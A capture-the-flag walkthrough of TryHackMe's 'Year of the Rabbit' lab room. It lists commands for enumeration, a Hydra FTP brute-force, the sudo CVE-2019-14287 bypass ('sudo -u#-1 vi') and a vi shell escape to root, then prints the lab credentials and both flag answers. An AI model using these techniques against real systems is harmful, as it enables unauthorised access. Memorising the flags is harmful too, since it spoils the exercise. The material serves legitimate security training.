# Year of the Rabbit

![101 Year of the Rabbit](../assets/yearoftherabbit.jpg)

- **Room:** https://tryhackme.com/room/yearoftherabbit
- **Difficulty:** Easy
- **Duration:** 45 min
- **Type:** CTF — single vulnerable Linux machine, user and root flags, with deliberate rabbit holes
- **Creator:** MuirlandOracle (creator's own writeup attribution; not verified on the official room card)
- **Official description:** "Time to enter the warren..." — "Can you hack into the Year of the Rabbit box without falling down a hole?"

## Learning objectives

- Perform service enumeration and recognise when anonymous FTP is not available.
- Inspect page source and linked assets for clues hidden outside the visible page.
- Intercept HTTP redirects with Burp Suite to reveal hidden directories.
- Extract appended data from an image file with `strings`.
- Brute-force an FTP login from a recovered password list with Hydra.
- Decode credentials encoded in Brainfuck, an esoteric programming language.
- Follow login-banner clues and locate hidden files with `locate` / `find` and `ls -la`.
- Move laterally between Linux users using plaintext credentials.
- Read `sudo -l` carefully, including `(ALL, !root)` restrictions.
- Exploit CVE-2019-14287 (`sudo -u#-1`) combined with a `vi` shell escape for privilege escalation.

## Tools used

OpenVPN (or AttackBox), Nmap, a web browser, Burp Suite, Gobuster/dirb/ffuf/feroxbuster for directory enumeration, `strings`, Hydra (or ncrack), an FTP client, a Brainfuck decoder/interpreter, SSH, standard Linux commands (`ls -la`, `cat`, `su`, `id`, `whoami`, `locate`, `find`, `sudo -l`), and GTFOBins as a reference for `vi`.

## Diagrams

### The attack chain — warren entrance to root

```mermaid
flowchart LR
    A[Nmap<br/>21 FTP / 22 SSH / 80 HTTP] --> B[Apache page source<br/>assets/style.css clue]
    B --> C[/sup3r_s3cr3t_fl4g.php<br/>redirect / rickroll decoy]
    C --> D[Burp intercept<br/>/intermediary.php<br/>hidden_directory]
    D --> E[Hidden directory<br/>Hot_Babe.png]
    E --> F[strings<br/>ftpuser + password list]
    F --> G[Hydra FTP<br/>ftpuser]
    G --> H[Eli's_Creds.txt<br/>Brainfuck]
    H --> I[SSH as eli]
    I --> J[/usr/games/s3cr3t<br/>hidden message]
    J --> K[su gwendoline<br/>user.txt flag]
    K --> L[sudo -l<br/>ALL, !root vi]
    L --> M[sudo -u#-1 vi<br/>CVE-2019-14287]
    M --> N[root<br/>root.txt flag]
```

*Diagram: every step hands you the next credential — web clue to FTP list, FTP file to SSH, banner clue to the second user, then a sudo quirk to root. Diagram created for this writeup.*

### Rabbit holes vs the real path

```mermaid
flowchart TD
    A[Enumeration findings] --> B[Decoys: anonymous FTP fails,<br/>sup3r_s3cr3t_fl4g rickroll,<br/>assets video / wrong-place hint]
    A --> C[Real path: Burp the redirect<br/>to the hidden directory]
    C --> D[Credentials chain:<br/>ftpuser, eli, gwendoline]
    D --> E[CVE-2019-14287<br/>sudo -u#-1 + vi escape]
```

*Diagram: the loud "secret flag" page is the trap; intercepting its redirect is the way down the warren. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP. Only scan targets you are authorised to test.

### 1. Reconnaissance — FTP, SSH, and HTTP

```bash
nmap -sC -sV -Pn -p- <TARGET_IP>
```

Three open TCP services: 21 FTP, 22 SSH, and 80 HTTP (Apache2 default page). Anonymous FTP login fails, and SSH needs credentials, so start with the web server.

### 2. Page source — the stylesheet clue

The Apache default page looks ordinary, but its source links an external stylesheet instead of the usual inline styles. Follow it:

```bash
curl http://<TARGET_IP>/
curl http://<TARGET_IP>/assets/style.css
```

`assets/style.css` points to `/sup3r_s3cr3t_fl4g.php`. Directory enumeration also finds `/assets`:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
# /assets
```

### 3. The rickroll redirect — intercept it with Burp

Visiting `/sup3r_s3cr3t_fl4g.php` tells you to turn off JavaScript and redirects you to a Rick Astley video — a deliberate rabbit hole (the room warns you to turn your volume up). The audio hints you are "looking in the wrong place" and conspicuously burps: use **Burp Suite**.

Intercept the request to `/sup3r_s3cr3t_fl4g.php` and forward it step by step. The redirect chain stops at `/intermediary.php` with a `hidden_directory` parameter revealing a hidden directory (for example `/WExYY3Cv-qU` in one walkthrough — read the exact value from your own intercepted response). Browse that hidden directory: it is indexable and contains one file, `Hot_Babe.png`.

```bash
wget http://<TARGET_IP>/<hidden_directory>/Hot_Babe.png
```

### 4. Strings in the image — an FTP password list

The image is not steghide-protected; the data is appended in plain sight:

```bash
strings Hot_Babe.png | tail -n 100
```

Near the end, a message says everything after it is a potential FTP password and the username is `ftpuser`. Save that trailing list as your wordlist (adjust the line numbers to your copy):

```bash
sed -n '1792,$p' Hot_Babe.png > wordlist.txt
```

### 5. Hydra against FTP — Eli's credentials, in Brainfuck

```bash
hydra -l ftpuser -P wordlist.txt ftp://<TARGET_IP>
# ftpuser / 5iez1wGXKfPKQ
```

Log in over FTP and download the only file:

```bash
ftp <TARGET_IP>
# Name: ftpuser
ftp> ls -la
ftp> get "Eli's_Creds.txt"
ftp> bye
cat "Eli's_Creds.txt"
```

The contents are **Brainfuck** — runs of `+ - < > [ ] . ,` characters. Run them through a Brainfuck interpreter/decoder to reveal SSH credentials: `eli` / `DSpDiM1wAEwid`.

### 6. SSH as eli — the banner clue

```bash
ssh eli@<TARGET_IP>
# password: DSpDiM1wAEwid
ls -la
```

There is no user flag in eli's home. The login banner says root has left gwendoline a hidden message in their "leet s3cr3t hiding place", and the user flag sits in `/home/gwendoline/user.txt`, unreadable as eli. Find the hiding place:

```bash
locate s3cr3t
# /usr/games/s3cr3t
ls -la /usr/games/s3cr3t
cat "/usr/games/s3cr3t/.th1s_m3ss4ag3_15_f0r_gw3nd0l1n3_0nly!"
```

The hidden message (world-readable, despite being "for gwendoline only") scolds gwendoline for a weak password and prints it: `MniVCQVhQHUNI`.

### 7. Lateral movement to gwendoline — the user flag

```bash
su gwendoline
# password: MniVCQVhQHUNI
cat /home/gwendoline/user.txt
```

**Answer — user flag: `THM{1107174691af9ff3681d2b5bdb5740b1589bae53}`**

### 8. sudo -l — `(ALL, !root)` and CVE-2019-14287

```bash
sudo -l
# (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt
```

Gwendoline may run `vi` on her own `user.txt` as any user **except** root. A plain `sudo vi` shell escape therefore cannot directly give root — but the sudo version is vulnerable to **CVE-2019-14287**: specifying user ID `-1` is not matched against the `!root` restriction, and sudo treats `-1` as UID 0, i.e. root.

```bash
sudo -u#-1 /usr/bin/vi /home/gwendoline/user.txt
```

Inside `vi`, escape to a shell (GTFOBins-style):

```text
:!/bin/bash
```

or:

```text
:set shell=/bin/sh
:shell
```

Confirm and read the root flag:

```bash
whoami
# root
cat /root/root.txt
```

**Answer — root flag: `THM{8d6f163a87a1c80de27a4fd61aef0f3a0ecf9161}`**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is the user flag? | `THM{1107174691af9ff3681d2b5bdb5740b1589bae53}` |
| 1 | What is the root flag? | `THM{8d6f163a87a1c80de27a4fd61aef0f3a0ecf9161}` |

Note: 2 entries (1 task) — 2 scored answers and no no-answer prompts. Verification: slug `yearoftherabbit`, Easy, 45 min verified against Bharat's completed-list card, overriding secondary listings; question wording follows the official room, and both flag values agree across public walkthroughs. Caveats: the hidden-directory name is read from the intercepted `/intermediary.php` redirect in your own session (one walkthrough shows `/WExYY3Cv-qU`) — do not hard-code it; the exact `sed` line range for extracting the FTP wordlist from `Hot_Babe.png` depends on your copy, so check with `strings` first; credentials along the chain are `ftpuser` / `5iez1wGXKfPKQ`, then `eli` / `DSpDiM1wAEwid` (Brainfuck-decoded from `Eli's_Creds.txt`), then `gwendoline` / `MniVCQVhQHUNI` from `/usr/games/s3cr3t/.th1s_m3ss4ag3_15_f0r_gw3nd0l1n3_0nly!`; the privilege escalation is CVE-2019-14287 (`sudo -u#-1`) bypassing the `(ALL, !root)` restriction, not a plain `sudo vi` escape. Creator MuirlandOracle is attribution from the creator's own writeup, not verified on the official room card.

## Key takeaways

- **Read the source, not just the page.** An external stylesheet on a default Apache page was the first real clue.
- **Intercept redirects.** The "secret flag" page was a rickroll decoy; Burp revealed the `/intermediary.php` hop and its `hidden_directory` parameter.
- **Check appended data before stego tools.** `strings` on `Hot_Babe.png` exposed an entire FTP password list — no steghide needed.
- **A recovered list is a wordlist.** Hydra turned the image's trailing lines into a working `ftpuser` login.
- **Encoding is not encryption.** Brainfuck hid eli's SSH credentials only until they were run through an interpreter.
- **Banners and hidden files leak.** Root's login message pointed to `/usr/games/s3cr3t`, and the "gwendoline only" message was world-readable with her password inside.
- **Read `sudo -l` literally.** `(ALL, !root)` looks safe, but CVE-2019-14287 lets `-1` slip past the restriction and land on UID 0.
- **Editors are shells.** `vi` under sudo is a GTFOBins escape waiting to happen.
- **Defensive fixes:** remove hidden/test directories and appended data from web assets, enforce strong unique passwords, restrict FTP/SSH credential reuse, set strict permissions on private messages, patch sudo (CVE-2019-14287), and avoid granting editors via sudo.

## Sources

- Official room: https://tryhackme.com/room/yearoftherabbit
